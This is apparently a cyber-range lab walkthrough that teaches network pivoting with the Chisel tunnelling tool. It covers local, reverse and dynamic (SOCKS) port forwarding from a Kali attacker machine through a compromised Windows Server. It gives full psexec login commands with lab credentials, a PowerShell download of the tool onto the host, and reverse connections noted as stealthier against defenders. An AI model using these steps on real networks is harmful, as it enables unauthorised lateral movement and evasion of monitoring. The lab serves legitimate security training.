## INTRODUCTION

Network pivoting is a critical skill for navigating segmented networks where direct access is restricted. In this scenario, you will use **Chisel** to create a secure tunnel over HTTP, enabling lateral movement when standard SSH is blocked. You will configure a **Kali Linux** attacker machine and a **Windows Server** pivot point to execute local, reverse, and dynamic port forwarding. This approach ensures access resilience using a standalone binary that requires no installation dependencies.

> |   |   |
> |---|---|
> ||**Key Point: Prerequisites**|
> 
> Source: https://github.com/jpillora/chisel  
> Please review the SSH Tunneling scenarios if foundational knowledge is needed.

## LAB ACCESS GUIDELINES

To support the completion of this scenario, you are provided with various VMs. Browser-based access is provided via the RDP service for the GUI.

|   |   |   |   |
|---|---|---|---|
|**VM**|**IP**|**Username**|**Password**|
|Kali|192.168.125.50|kali|password|
|WindowsServer01|192.168.125.30|rangeadmin|password_CR1|
|WindowsServer02|10.10.10.40|kevin|p1vot1ng!|

For VPN access steps, see the Rules section.

## OBJECTIVE

You will operate the Kali VM as the attacker machine. By the end of this session, you will be able to deploy the Chisel tool to execute local port forwarding, reverse port forwarding, and dynamic port forwarding. These steps provide practical experience in traversing network boundaries in a controlled environment.

## CHISEL BASICS

The chisel binary contains both client and server functionality in a single executable.

> |   |   |
> |---|---|
> ||**Key Point: Binary Location**|
> 
> The chisel binaries are located in **/home/rangeadmin**.

### Server Mode

Chisel server mode handles the forwarding of connections, similar to an SSH server. It listens on a defined port when executed.

Usage syntax: `chisel server options`

Common options include:

|   |   |
|---|---|
|Option|Description|
|--host|Defines the HTTP listening host – the network interface (defaults to the environment variable HOST and falls back to 0.0.0.0).|
|--port, -p|Defines the HTTP listening port (defaults to the environment variable PORT and falls back to port 8080).|
|--reverse|Allow clients to specify reverse port forwarding remotes in addition to normal remotes.|
|-v|Enable verbose logging.|

You can view the full list of options by executing: `chisel server --help`

### Client Mode

Chisel client mode connects to the server and specifies which connections to tunnel. This mode dictates the direction and destination of the traffic.

Usage syntax: `chisel client [options] <server> <remote> [remote] [remote]`

- `<server>` is the URL to the chisel server.
    
- `<remote>`s are remote connections tunnelled through the server. These remotes are in the form: `<local-host>:<local-port>:<remote-host>:<remote-port>/<protocol>`
    
    - `local-host` defaults to 0.0.0.0 (all interfaces) if not specified.
        
    - `local-port` defaults to remote-port if not specified.
        
    - `remote-port` is required *.
        
    - `remote-host` defaults to 0.0.0.0 (server localhost) if not specified.
        
    - `protocol` defaults to TCP.
        

You can view the full list of options by executing: `chisel client --help`

## LOCAL PORT FORWARDING

Having established the basics of Chisel's client and server modes, we will now apply them to a standard pivot scenario. Local port forwarding allows you to access an internal service on a target network by binding it to a local port on your attack machine.

In this lab, we use Windows Server as the pivot because it lacks a default SSH installation. Using the network setup below, and assuming credential access to WindowsServer01, we will download the chisel binary and forward traffic to a service on WindowsServer02.

![](https://cdn.cyberranges.com/public/user/6412da94d3eed4001edf58bd/ff23a046_pivotwithchisel1.png)

Use impacket psexec to obtain an interactive session on WindowsServer01, then download the chisel binary. First, set up an HTTP server to host the file.

```
python3 -m http.server 8080
```

Connect and use PowerShell to download the binary.

```
impacket-psexec rangeadmin:'password_CR1'@192.168.125.30


cd c:\

powershell IWR -Uri "http://192.168.125.10:8080/chisel_windows.exe" -Outfile "chisel_windows.exe"
```

Once downloaded, run Chisel in server mode on port 8000 in the background.

```
start /B "" .\chisel_windows.exe server -p 8000 &
```

![](https://cdn.cyberranges.com/public/user/6412da94d3eed4001edf58bd/a7ce2e68_2023-07-13_17-22.png)

With the server running, use Chisel in client mode on the Kali machine to forward traffic through WindowsServer01 to reach WindowsServer02. Configure local port forwarding to map the remote RDP port (3389) to a local port.

```
./chisel_linux client -v 192.168.125.30:8000 127.0.0.1:3388:10.10.10.40:3389
```

You can now use rdesktop to establish a session on WindowsServer02 via the local tunnel.

```
rdesktop 127.0.0.1:3388 -u kevin -p 'p1vot1ng!'
```

![](https://cdn.cyberranges.com/public/user/6412da94d3eed4001edf58bd/25d1c9db_2023-07-13_17-49.png)

### Command Breakdown

**Command:** `./chisel_linux client -v 192.168.125.30:8000 127.0.0.1:3388:10.10.10.40:3389`

|   |   |
|---|---|
|Parameter|Description|
|192.168.125.30:8000|Specifies the active Chisel server on WindowsServer01.|
|127.0.0.1|Interface to bind on the client side (Kali).|
|3388|Port to bind on the client side. (Distinct from 3389 to avoid conflict).|
|10.10.10.40|The target remote IP (WindowsServer02).|
|3389|The target remote Port (RDP).|

> |   |   |
> |---|---|
> ||**Easy to Confuse: Port Mapping**|
> 
> In local port forwarding, it is easy to confuse the binding port (3388) with the target port (3389). We use different ports here to avoid conflicts if the attacker machine is already running an RDP service, but technically they could be the same if the local port is free.

## REVERSE PORT FORWARDING

With local forwarding established, we now address scenarios where inbound connections to the pivot are blocked or monitored. Reverse port forwarding runs the Chisel server on the attacker machine and the client on the pivot target, initiating the connection outbound from the compromised host. This method is often stealthier as it avoids opening new listening ports on the target.

Using the same network scenario, launch the Chisel server on the Kali machine.

```
./chisel_linux server -p 8000 --reverse
```

Connect to WindowsServer01 using impacket psexec and start the Chisel client to connect back to Kali.

```
start /B "" .\chisel_windows.exe client 192.168.125.10:8000 R:127.0.0.1:3388:10.10.10.40:3389 &
```

Once established, connect to WindowsServer02 via RDP using the local binding on Kali.

### Command Breakdown

**Command:** `... client 192.168.125.10:8000 R:127.0.0.1:3388:10.10.10.40:3389`

|   |   |
|---|---|
|Parameter|Description|
|192.168.125.10:8000|Specifies the Chisel server running on the Kali machine.|
|R|Instructs the server that the remote is a reverse port forward.|
|127.0.0.1|Interface to bind on the server side (Kali).|
|3388|Port to bind on the server side.|
|10.10.10.40|The target remote IP.|
|3389|The target remote Port.|

> |   |   |
> |---|---|
> ||**Reflection Point:** Why might a defender easily spot a Local Port Forward compared to a Reverse Port Forward?|

_Model Answer: Local Port Forwarding usually requires opening a new listening port on the compromised pivot machine to accept connections. Defenders scanning for new open ports or listening processes on their servers can detect this anomaly quickly. Reverse forwarding initiates the connection outbound, often mimicking legitimate traffic patterns._

## DYNAMIC PORT FORWARDING

Reverse forwarding effectively handles specific ports; however, accessing multiple services across a network requires a more scalable approach. Dynamic port forwarding utilizes a SOCKS proxy to tunnel traffic to any destination through the pivot point without defining static 1-to-1 mappings.

Building on the previous configuration, we will enable the SOCKS capability on the Chisel server running on Kali.

```
./chisel_linux server -p 8000 --reverse --socks5
```

Connect to WindowsServer01 via impacket psexec and initiate the reverse dynamic client connection.

```
start /B "" .\chisel_windows.exe client 192.168.125.10:8000 R:socks &
```

With the SOCKS proxy active, use `proxychains` to tunnel tools (like rdesktop) to the target. Ensure `proxychains4.conf` is configured correctly.

```
proxychains4 rdesktop 10.10.10.40 -u kevin -p 'p1vot1ng!'
```

> |   |   |
> |---|---|
> ||**Watch out for this: Proxychains Configuration**|
> 
> When using Dynamic Port Forwarding, standard tools will not automatically know to use the tunnel. You must ensure that `proxychains4.conf` is configured to point to the correct localhost port (default 1080 or the one you specified) and prefix your commands with `proxychains` (or `proxychains4`).

### Command Breakdown

**Command:** `... client 192.168.125.10:8000 R:socks`

|   |   |
|---|---|
|Parameter|Description|
|192.168.125.10:8000|Specifies the server running on the Kali machine.|
|R:socks|Instructs the server to start a reverse SOCKS proxy.|

By default, the proxy binds to `127.0.0.1:1080`. To customize the binding, use the syntax:

`R:127.0.0.1:4000:socks` (Binds to port 4000).

**NOTE:** While Chisel encapsulates traffic in HTTP, network monitoring tools that perform Deep Packet Inspection (DPI) may still identify the tunnelled protocol anomalies within the HTTP stream.

## CONCLUSION

You have successfully configured Chisel to bypass network restrictions using HTTP tunneling. By implementing local, reverse, and dynamic port forwarding, you demonstrated how to maintain connectivity in environments where SSH is unavailable. These techniques provide a robust mechanism for lateral movement and accessing segmented network resources using a single, cross-platform binary.